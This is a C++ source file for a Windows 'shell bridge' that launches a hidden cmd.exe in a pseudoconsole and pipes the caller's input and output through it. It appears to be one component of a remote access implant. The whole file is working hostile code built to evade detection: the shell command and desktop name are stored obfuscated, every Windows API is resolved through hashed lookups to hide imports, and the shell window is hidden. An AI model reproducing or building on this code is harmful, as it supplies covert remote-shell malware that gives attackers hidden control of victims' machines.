#include "shell_bridge.h"

#include <Windows.h>

#include <string>
#include <string_view>
#include <thread>
#include <vector>

#include "api_resolver.h"
#include "diag_log.h"
#include "obfuscated_string.h"

namespace {

constexpr rpc::api::ObfuscatedAscii kDesktopName{"Winsta0\\Default"};
constexpr rpc::api::ObfuscatedAscii kShellCommandLine{"cmd.exe /Q"};

bool IsUsableHandle(HANDLE handle) {
    return handle != nullptr && handle != INVALID_HANDLE_VALUE;
}

bool WriteAll(HANDLE handle, std::string_view bytes) {
    const auto writeFile =
        rpc::api::Resolve<decltype(&WriteFile)>(rpc::api::H_WriteFile);
    if (writeFile == nullptr) {
        return false;
    }

    std::size_t offset = 0;
    while (offset < bytes.size()) {
        DWORD written = 0;
        const DWORD remaining = static_cast<DWORD>(bytes.size() - offset);
        if (!writeFile(
                handle,
                bytes.data() + offset,
                remaining,
                &written,
                nullptr) ||
            written == 0) {
            return false;
        }
        offset += written;
    }
    return true;
}

void CloseHandleIfNeeded(HANDLE& handle) {
    if (!IsUsableHandle(handle)) {
        return;
    }
    const auto closeHandle =
        rpc::api::Resolve<decltype(&CloseHandle)>(rpc::api::H_CloseHandle);
    if (closeHandle != nullptr) {
        closeHandle(handle);
    }
    handle = nullptr;
}

void CancelThreadIo(HANDLE thread) {
    const auto getCurrentProcess =
        rpc::api::Resolve<decltype(&GetCurrentProcess)>(
            rpc::api::H_GetCurrentProcess);
    const auto duplicateHandle =
        rpc::api::Resolve<decltype(&DuplicateHandle)>(
            rpc::api::H_DuplicateHandle);
    const auto cancelSynchronousIo =
        rpc::api::Resolve<decltype(&CancelSynchronousIo)>(
            rpc::api::H_CancelSynchronousIo);
    if (getCurrentProcess == nullptr ||
        duplicateHandle == nullptr ||
        cancelSynchronousIo == nullptr) {
        return;
    }

    HANDLE duplicate = nullptr;
    const HANDLE process = getCurrentProcess();
    if (duplicateHandle(
            process,
            thread,
            process,
            &duplicate,
            0,
            FALSE,
            DUPLICATE_SAME_ACCESS)) {
        cancelSynchronousIo(duplicate);
        CloseHandleIfNeeded(duplicate);
    }
}

}  // namespace

int RunShellBridge() {
    const auto createPipe =
        rpc::api::Resolve<decltype(&CreatePipe)>(rpc::api::H_CreatePipe);
    const auto setHandleInformation =
        rpc::api::Resolve<decltype(&SetHandleInformation)>(
            rpc::api::H_SetHandleInformation);
    const auto createPseudoConsole =
        rpc::api::Resolve<decltype(&CreatePseudoConsole)>(
            rpc::api::H_CreatePseudoConsole);
    const auto closePseudoConsole =
        rpc::api::Resolve<decltype(&ClosePseudoConsole)>(
            rpc::api::H_ClosePseudoConsole);
    const auto initializeAttributeList =
        rpc::api::Resolve<decltype(&InitializeProcThreadAttributeList)>(
            rpc::api::H_InitializeProcThreadAttributeList);
    const auto updateAttribute =
        rpc::api::Resolve<decltype(&UpdateProcThreadAttribute)>(
            rpc::api::H_UpdateProcThreadAttribute);
    const auto deleteAttributeList =
        rpc::api::Resolve<decltype(&DeleteProcThreadAttributeList)>(
            rpc::api::H_DeleteProcThreadAttributeList);
    const auto createProcessW =
        rpc::api::Resolve<decltype(&CreateProcessW)>(
            rpc::api::H_CreateProcessW);
    const auto getStdHandle =
        rpc::api::Resolve<decltype(&GetStdHandle)>(rpc::api::H_GetStdHandle);
    const auto readFile =
        rpc::api::Resolve<decltype(&ReadFile)>(rpc::api::H_ReadFile);
    const auto waitForSingleObject =
        rpc::api::Resolve<decltype(&WaitForSingleObject)>(
            rpc::api::H_WaitForSingleObject);
    const auto getExitCodeProcess =
        rpc::api::Resolve<decltype(&GetExitCodeProcess)>(
            rpc::api::H_GetExitCodeProcess);
    const auto getLastError =
        rpc::api::Resolve<decltype(&GetLastError)>(rpc::api::H_GetLastError);
    if (createPipe == nullptr ||
        setHandleInformation == nullptr ||
        createPseudoConsole == nullptr ||
        closePseudoConsole == nullptr ||
        initializeAttributeList == nullptr ||
        updateAttribute == nullptr ||
        deleteAttributeList == nullptr ||
        createProcessW == nullptr ||
        getStdHandle == nullptr ||
        readFile == nullptr ||
        waitForSingleObject == nullptr ||
        getExitCodeProcess == nullptr ||
        getLastError == nullptr) {
        DEBUG_ERROR("[SHELL-BRIDGE] Required Win32 APIs are unavailable.\n");
        return 1;
    }

    HANDLE parentInput = getStdHandle(STD_INPUT_HANDLE);
    HANDLE parentOutput = getStdHandle(STD_OUTPUT_HANDLE);
    if (!IsUsableHandle(parentInput) || !IsUsableHandle(parentOutput)) {
        DEBUG_ERROR("[SHELL-BRIDGE] Standard handles are unavailable.\n");
        return 2;
    }

    SECURITY_ATTRIBUTES securityAttributes{};
    securityAttributes.nLength = sizeof(securityAttributes);
    securityAttributes.bInheritHandle = TRUE;

    HANDLE ptyInputRead = nullptr;
    HANDLE ptyInputWrite = nullptr;
    HANDLE ptyOutputRead = nullptr;
    HANDLE ptyOutputWrite = nullptr;
    HPCON pseudoConsole = nullptr;
    PROCESS_INFORMATION process{};
    bool attributeListInitialized = false;
    LPPROC_THREAD_ATTRIBUTE_LIST attributeList = nullptr;
    std::vector<BYTE> attributeStorage;

    auto cleanup = [&] {
        if (attributeListInitialized && attributeList != nullptr) {
            deleteAttributeList(attributeList);
            attributeListInitialized = false;
        }
        if (pseudoConsole != nullptr) {
            closePseudoConsole(pseudoConsole);
            pseudoConsole = nullptr;
        }
        CloseHandleIfNeeded(process.hThread);
        CloseHandleIfNeeded(process.hProcess);
        CloseHandleIfNeeded(ptyInputRead);
        CloseHandleIfNeeded(ptyInputWrite);
        CloseHandleIfNeeded(ptyOutputRead);
        CloseHandleIfNeeded(ptyOutputWrite);
    };

    if (!createPipe(
            &ptyInputRead,
            &ptyInputWrite,
            &securityAttributes,
            0) ||
        !setHandleInformation(
            ptyInputWrite,
            HANDLE_FLAG_INHERIT,
            0) ||
        !createPipe(
            &ptyOutputRead,
            &ptyOutputWrite,
            &securityAttributes,
            0) ||
        !setHandleInformation(
            ptyOutputRead,
            HANDLE_FLAG_INHERIT,
            0)) {
        DEBUG_ERROR("[SHELL-BRIDGE] Pipe creation failed.\n");
        cleanup();
        return 3;
    }

    const HRESULT pseudoResult = createPseudoConsole(
        COORD{120, 32},
        ptyInputRead,
        ptyOutputWrite,
        0,
        &pseudoConsole);
    if (FAILED(pseudoResult)) {
        DEBUG_ERROR(
            "[SHELL-BRIDGE] CreatePseudoConsole failed hr=0x",
            static_cast<unsigned int>(pseudoResult),
            '\n');
        cleanup();
        return 4;
    }

    SIZE_T attributeBytes = 0;
    initializeAttributeList(nullptr, 1, 0, &attributeBytes);
    attributeStorage.assign(attributeBytes, 0);
    attributeList = reinterpret_cast<LPPROC_THREAD_ATTRIBUTE_LIST>(
        attributeStorage.data());
    attributeListInitialized =
        attributeBytes != 0 &&
        initializeAttributeList(attributeList, 1, 0, &attributeBytes);
    if (!attributeListInitialized ||
        !updateAttribute(
            attributeList,
            0,
            PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
            pseudoConsole,
            sizeof(pseudoConsole),
            nullptr,
            nullptr)) {
        DEBUG_ERROR("[SHELL-BRIDGE] Pseudoconsole attribute setup failed.\n");
        cleanup();
        return 5;
    }

    STARTUPINFOEXW startup{};
    startup.StartupInfo.cb = sizeof(startup);
    startup.StartupInfo.dwFlags =
        STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    startup.StartupInfo.wShowWindow = SW_HIDE;
    startup.lpAttributeList = attributeList;
    std::wstring desktop = rpc::api::DecodeWideString(kDesktopName);
    startup.StartupInfo.lpDesktop = desktop.data();
    std::wstring commandLine =
        rpc::api::DecodeWideString(kShellCommandLine);
    if (!createProcessW(
            nullptr,
            commandLine.data(),
            nullptr,
            nullptr,
            FALSE,
            EXTENDED_STARTUPINFO_PRESENT | CREATE_UNICODE_ENVIRONMENT,
            nullptr,
            nullptr,
            &startup.StartupInfo,
            &process)) {
        DEBUG_ERROR("[SHELL-BRIDGE] Shell process creation failed.\n");
        cleanup();
        return 6;
    }
    // CreatePseudoConsole borrows these handles during process attachment.
    // Close them only after CreateProcess has transferred the ConPTY.
    CloseHandleIfNeeded(ptyInputRead);
    CloseHandleIfNeeded(ptyOutputWrite);
    deleteAttributeList(attributeList);
    attributeListInitialized = false;
    CloseHandleIfNeeded(process.hThread);

    std::thread upstream([&] {
        char buffer[4096];
        while (true) {
            DWORD read = 0;
            if (!readFile(
                    parentInput,
                    buffer,
                    static_cast<DWORD>(sizeof(buffer)),
                    &read,
                    nullptr)) {
                const DWORD error = getLastError();
                if (error != ERROR_OPERATION_ABORTED) {
                    DEBUG_ERROR(
                        "[SHELL-BRIDGE] Parent input read failed error=",
                        error,
                        '\n');
                }
                return;
            }
            if (read == 0) {
                DEBUG_ERROR("[SHELL-BRIDGE] Parent input closed.\n");
                return;
            }
            if (!WriteAll(
                    ptyInputWrite,
                    std::string_view(buffer, read))) {
                DEBUG_ERROR(
                    "[SHELL-BRIDGE] ConPTY input write failed error=",
                    getLastError(),
                    '\n');
                return;
            }
        }
    });
    std::thread downstream([&] {
        char buffer[4096];
        while (true) {
            DWORD read = 0;
            if (!readFile(
                    ptyOutputRead,
                    buffer,
                    static_cast<DWORD>(sizeof(buffer)),
                    &read,
                    nullptr) ||
                read == 0 ||
                !WriteAll(
                    parentOutput,
                    std::string_view(buffer, read))) {
                return;
            }
        }
    });

    waitForSingleObject(process.hProcess, INFINITE);
    DWORD exitCode = 0;
    (void)getExitCodeProcess(process.hProcess, &exitCode);
    closePseudoConsole(pseudoConsole);
    pseudoConsole = nullptr;
    downstream.join();
    CancelThreadIo(upstream.native_handle());
    upstream.join();

    CloseHandleIfNeeded(process.hProcess);
    CloseHandleIfNeeded(ptyInputWrite);
    CloseHandleIfNeeded(ptyOutputRead);
    return static_cast<int>(exitCode);
}
